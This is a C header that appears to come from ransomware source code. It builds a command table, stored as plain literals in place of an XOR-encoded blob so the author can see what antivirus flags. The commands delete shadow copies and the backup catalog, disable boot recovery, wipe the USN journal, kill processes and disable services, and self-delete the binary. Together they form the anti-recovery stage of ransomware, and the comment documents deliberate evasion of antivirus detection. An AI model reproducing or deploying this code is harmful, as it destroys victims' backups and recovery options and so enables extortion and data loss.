#pragma once
/* BISECT SHIM: plain literals instead of XOR blob - isolates cmdblob from AV blame */
static WCHAR KC_W[640];
static const WCHAR* KC_cmd(int id) {
    switch (id) {
    case 0: lstrcpyW(KC_W, L"vssadmin.exe delete shadows /all /quiet"); break;
    case 1: lstrcpyW(KC_W, L"wbadmin.exe delete catalog -quiet"); break;
    case 2: lstrcpyW(KC_W, L"vssadmin.exe resize shadowstorage /for=C: /on=C: /maxsize=401MB"); break;
    case 3: lstrcpyW(KC_W, L"bcdedit.exe\" /set {default} recoveryenabled No"); break;
    case 4: lstrcpyW(KC_W, L"bcdedit.exe\" /set {default} bootstatuspolicy ignoreallfailures"); break;
    case 5: lstrcpyW(KC_W, L"powercfg.exe\" /h off"); break;
    case 6: lstrcpyW(KC_W, L"fsutil.exe\" usn deletejournal /d C:"); break;
    case 7: lstrcpyW(KC_W, L"schtasks /Delete /F /TN x"); break;
    case 8: lstrcpyW(KC_W, L"cmd.exe /c ping -n 45 127.0.0.1 >nul & del /f /q \""); break;
    case 9: lstrcpyW(KC_W, L"sc.exe config  start= disabled"); break;
    case 10: lstrcpyW(KC_W, L"taskkill /f /im x"); break;
    }
    return KC_W;
}
#define KC_VSS_DEL_W KC_cmd(0)
#define KC_WBA_DEL_W KC_cmd(1)
#define KC_VSS_RESIZE_W KC_cmd(2)
#define KC_BCED_1_W KC_cmd(3)
#define KC_BCED_2_W KC_cmd(4)
#define KC_POWERCFG_W KC_cmd(5)
#define KC_FSUTIL_W KC_cmd(6)
#define KC_SCHT_DEL_W KC_cmd(7)
#define KC_SELF_DEL_W KC_cmd(8)
#define KC_SC_CFG_W KC_cmd(9)
#define KC_KILL_PROC_W KC_cmd(10)